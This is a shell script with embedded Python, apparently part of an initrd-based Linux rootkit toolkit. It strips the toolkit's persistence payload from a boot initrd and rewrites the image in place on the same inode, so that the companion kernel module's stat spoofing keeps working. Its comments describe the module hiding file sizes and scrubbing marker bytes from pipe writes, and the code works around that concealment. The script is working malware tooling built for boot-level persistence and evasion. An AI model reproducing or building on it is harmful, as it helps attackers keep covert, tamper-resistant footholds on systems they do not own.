#!/bin/bash
# strip_initrd.sh — remove our payload from an initrd by repacking it
# in place (same inode, so the module's stat spoof baseline stays valid).
#
# Usage: strip_initrd.sh <initrd>
# Exit 0 = stripped; 4 = nothing to strip; 3 = not injectable/unsupported.

set -u
INITRD="${1:?initrd}"
[ -f "$INITRD" ] || exit 3
SELF_DIR="$(cd "$(dirname "$0")" && pwd)"
EDIT="$SELF_DIR/cpio_edit.py"

python3 - "$INITRD" "$EDIT" <<'PY'
import sys, os, subprocess, tempfile, shutil

initrd, edit = sys.argv[1], sys.argv[2]
data = open(initrd, 'rb').read()

DEC = {'zst': ['zstd', '-dc'], 'lz4': ['lz4', '-dc'],
       'gz': ['gzip', '-dc'], 'xz': ['xz', '-dc']}
ENC = {'zst': ['zstd', '-q', '-19', '-c'],
       'lz4': ['lz4', '-lqf', '-', '/dev/stdout'],
       'gz': ['gzip', '-1', '-c'],
       'xz': ['xz', '-9', '-c']}

def detect(d):
    if d[:4] == b'\x28\xb5\x2f\xfd': return 'zst'
    if d[:4] == b'\x04\x22\x4d\x18': return 'lz4'
    if d[:4] == b'\x02\x21\x4c\x18': return 'lz4'
    if d[:2] == b'\x1f\x8b':        return 'gz'
    if d[:6] == b'\xfd7zXZ\x00':    return 'xz'
    return None

# Reuse the injector's layout logic (header-walked trailer, hybrid raw+zstd,
# raw cpio) so strip and inject can never disagree about the layout.
sys.path.insert(0, os.path.dirname(edit))
from initrd_inject import split_initrd
from cpio_edit import parse_archives, clean_name, ARTIFACTS

parts = split_initrd(data)
if not parts:
    sys.exit(3)
early, main, comp = parts

def decompress_to_file(blob, key, outpath, work):
    """Decompress via a regular temp file, never a pipe.

    While the module is armed, the write hook filters pipe writes from
    non-archive processes; python3 writing a compressed initrd or a binary
    cpio into a subprocess pipe gets marker bytes scrubbed and corrupts the
    stream.  File-backed I/O (fd>=3, not a pipe) is not filtered.
    """
    if key == 'cpio':
        open(outpath, 'wb').write(blob)
        return True
    inpath = outpath + '.comp'
    open(inpath, 'wb').write(blob)
    try:
        with open(outpath, 'wb') as out:
            r = subprocess.run(DEC[key] + [inpath], stdout=out,
                               stderr=subprocess.PIPE)
        return r.returncode == 0
    finally:
        try:
            os.unlink(inpath)
        except OSError:
            pass

def compress_to_file(inpath, key, outpath):
    if key == 'cpio':
        shutil.copyfile(inpath, outpath)
        return True
    cmd = [a if a != '-' else inpath for a in ENC[key]]
    if '-' not in ENC[key]:
        cmd.append(inpath)
    with open(outpath, 'wb') as out:
        r = subprocess.run(cmd, stdout=out, stderr=subprocess.PIPE)
    return r.returncode == 0

def archive_names(path):
    archives, _tail = parse_archives(open(path, 'rb').read())
    return {clean_name(n) for ar in archives for n, _ in ar['entries']}

def base_name(name):
    return name.rstrip('/').split('/')[-1]

work = tempfile.mkdtemp(prefix='nchstrip.')
try:
    cp = os.path.join(work, 'main.cpio')
    if not decompress_to_file(main, comp, cp, work):
        sys.exit(3)

    before_names = archive_names(cp)
    before_keep = {n for n in before_names if base_name(n) not in ARTIFACTS}

    rc = subprocess.run([sys.executable, edit, 'strip', cp]).returncode
    if rc == 4:
        sys.exit(4)
    if rc != 0:
        sys.exit(3)

    after_names = archive_names(cp)
    # Structural sanity: stripping must only remove known artifacts and must
    # never remove the init process or other boot-critical files.  A corrupt
    # repack that still scans clean for artifacts used to boot to
    # "No working init found".
    missing = before_keep - after_names
    if missing:
        print('[strip] missing entries after strip: %s'
              % sorted(missing)[:8], file=sys.stderr)
        sys.exit(3)
    if not any(n in after_names for n in
               ('init', 'sbin/init', 'usr/lib/systemd/systemd')):
        print('[strip] boot init missing after strip', file=sys.stderr)
        sys.exit(3)
    if any(base_name(n) in ARTIFACTS for n in after_names):
        print('[strip] persistence artifact remains after strip', file=sys.stderr)
        sys.exit(3)

    enc_out_path = os.path.join(work, 'main.enc')
    if not compress_to_file(cp, comp, enc_out_path):
        sys.exit(3)
    enc_out = open(enc_out_path, 'rb').read()

    new = early + enc_out
    if len(new) < 1000000:
        sys.exit(3)
    # Space guard: an in-place truncate+rewrite frees the old blocks first,
    # but a recompressed image can grow (gzip -1) — refuse rather than risk a
    # partial overwrite of the live initrd.
    st = os.statvfs(os.path.dirname(initrd) or '.')
    free = st.f_bavail * st.f_frsize
    with open(initrd, 'rb') as _f:
        cur = _f.seek(0, os.SEEK_END)   # stat is spoofed while the module is armed
    if len(new) > cur and free < (len(new) - cur) + 8 * 1024 * 1024:
        sys.exit(3)
    # in-place: truncate and rewrite the same inode
    with open(initrd, 'r+b') as f:
        f.write(new)
        f.truncate()
        f.flush()
        os.fsync(f.fileno())
    # Self-check the written image: it must parse, decompress without pipes,
    # keep every non-artifact entry, retain an init, and contain no payload.
    # On any doubt restore the original bytes (still in RAM).
    ok = False
    try:
        d2 = open(initrd, 'rb').read()
        p2 = split_initrd(d2)
        if p2:
            e2, m2, c2 = p2
            cp2 = os.path.join(work, 'check.cpio')
            if decompress_to_file(m2, c2, cp2, work):
                names2 = archive_names(cp2)
                blob2 = open(cp2, 'rb').read()
                ok = (bool(names2) and
                      not (before_keep - names2) and
                      any(n in names2 for n in
                          ('init', 'sbin/init', 'usr/lib/systemd/systemd')) and
                      not any(base_name(n) in ARTIFACTS for n in names2) and
                      not any(a.encode() in blob2 for a in ARTIFACTS))
    except OSError:
        ok = False
    if not ok:
        with open(initrd, 'r+b') as f:
            f.write(data)
            f.truncate()
            f.flush()
            os.fsync(f.fileno())
        sys.exit(3)
    sys.exit(0)
finally:
    shutil.rmtree(work, ignore_errors=True)
PY
